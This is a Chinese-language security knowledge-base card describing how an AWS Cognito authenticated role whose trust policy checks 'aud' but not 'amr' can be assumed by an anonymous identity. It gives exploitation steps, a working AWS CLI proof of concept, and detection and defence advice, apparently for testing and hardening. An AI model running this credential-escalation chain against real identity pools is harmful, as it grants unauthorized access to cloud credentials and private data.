---
id: cloud-cloud-iam-cognito-auth-role-missing-amr-openid-token-assume
title: Cognito 认证角色信任策略只校验 aud 未校验 amr：匿名身份 GetOpenIdToken 后 AssumeRoleWithWebIdentity 取得认证角色临时凭证
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: cognito-authenticated-role-trust-missing-amr-anonymous-assume
tags:
- cloud
- aws
- cognito
- iam
- assume-role
- trust-policy
- authentication-bypass
- openid
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1155
  verified_at: '2026-12-13T12:33:06+08:00'
  notes: 已对照原文核对：认证角色信任策略仅校验 aud 缺 amr，匿名 get-open-id-token 后 AssumeRoleWithWebIdentity 成功取得角色临时凭证，与原文实测一致；未复测。
url: /docs/cloud/cloud-iam/cloud-cloud-iam-cognito-auth-role-missing-amr-openid-token-assume/
draft: false
kb_aliases:
- Cognito 认证角色绕过
- 信任策略缺 amr
- get-open-id-token
- AssumeRoleWithWebIdentity
- 匿名身份代入认证角色
---

## 一句话结论

当 Cognito 身份池的"认证角色"信任策略只写 `StringEquals: {"cognito-identity.amazonaws.com:aud": "<身份池ID>"}` 而没有 `amr=authenticated` 条件时，未认证的匿名访客可用 `get-open-id-token` 获取自带 `amr: ["unauthenticated"]` 的 OIDC token，并直接以该 token 调用 `sts:AssumeRoleWithWebIdentity` 代入认证角色，取得本应只给已登录用户的临时 AWS 凭证。

## 原理

- Cognito 身份池通常配置两个 IAM 角色：未认证角色（访客）与认证角色（已登录用户）。IAM 角色信任策略通过条件区分两者，标准写法是 `ForAnyValue:StringLike: {"cognito-identity.amazonaws.com:amr": "authenticated"}`（或 unauthenticated）。
- `cognito-identity get-open-id-token` 对匿名 IdentityId 同样返回合法的 OIDC token：issuer 为 `cognito-identity.amazonaws.com`，`aud` 为身份池 ID，`amr` 为 `["unauthenticated"]`。
- `sts:AssumeRoleWithWebIdentity` 并不要求调用者先持有 AWS 凭证；它校验 token 签名/issuer 后，仅按目标角色的信任策略做条件判断。若信任策略只检查 `aud`（该值匿名 token 同样具备），amr 不被检查，代入成功。
- 于是"认证角色"的权限被匿名访客获得；若该角色绑定 S3 等业务权限，可直接读取敏感资源。
- 根因：把"用户是否登录"的保证完全寄托在 amr 条件上，而信任策略漏写；aud 只证明 token 来自本身份池，不证明用户经过认证。

## 触发条件

- 身份池 ID 可获取（前端 JS/配置/接口）；
- 开通了未认证身份（能拿匿名 IdentityId 与 OpenID token）；
- 目标角色的信任策略 Principal 为 `Federated: cognito-identity.amazonaws.com`，Condition 含 aud 但缺 amr 限制；
- 攻击者可访问 STS。

## 利用步骤

1. 获取 IdentityPoolId 与目标认证角色 ARN（前端配置、角色命名、策略泄露）。
2. `aws cognito-identity get-id --identity-pool-id <pool>` 取匿名 IdentityId。
3. `aws cognito-identity get-open-id-token --identity-id <id>` 取 OIDC Token。
4. `aws sts assume-role-with-web-identity --role-arn <认证角色ARN> --role-session-name poc --web-identity-token <token>` 取得临时凭证。
5. 用返回凭证访问认证角色权限内的资源（如私有 S3 桶），评估数据范围。

## PoC

```bash
POOL=us-east-1:<identity-pool-id>
ID=$(aws cognito-identity get-id --identity-pool-id "$POOL" --region us-east-1 --query IdentityId --output text)
TOKEN=$(aws cognito-identity get-open-id-token --identity-id "$ID" --region us-east-1 --query Token --output text)
aws sts assume-role-with-web-identity \
  --role-arn arn:aws:iam::<account-id>:role/<authenticated-role> \
  --role-session-name poc --web-identity-token "$TOKEN"
# 用返回的临时凭证访问角色权限内资源
```

## 变体与关联

- 变体：信任策略完全无 Condition 时，连 aud 都不校验，可跨账号用攻击者自有身份池代入（见关联卡）。
- 变体：若策略只写 `amr=authenticated` 而无 aud，则攻击者在自己身份池完成任意登录即可代入，属另一类混淆代理人问题。
- 关联：[[cloud-cloud-iam-cognito-trust-policy-missing-aud-cross-account-assume]]（缺 aud 的跨账号变体）、[[cloud-cloud-iam-cognito-identity-pool-anonymous-credentials-s3]]（匿名身份直取未认证角色凭证）。

## 检测与防御

- 防御：认证角色信任策略必须同时包含 `aud` 精确匹配与 `ForAnyValue:StringLike: {"cognito-identity.amazonaws.com:amr": "authenticated"}`；关闭不必要的未认证身份；认证角色最小权限。
- 检测：审计 CloudTrail 中 `AssumeRoleWithWebIdentity` 的角色会话与 token 声明（amr）——若未认证 token 成功代入认证角色即为异常；Cognito `GetOpenIdToken` 调用量异常；对身份池角色信任策略做配置基线扫描。
- 响应：补上 amr 条件、吊销会话、审计角色权限内资源的访问历史。
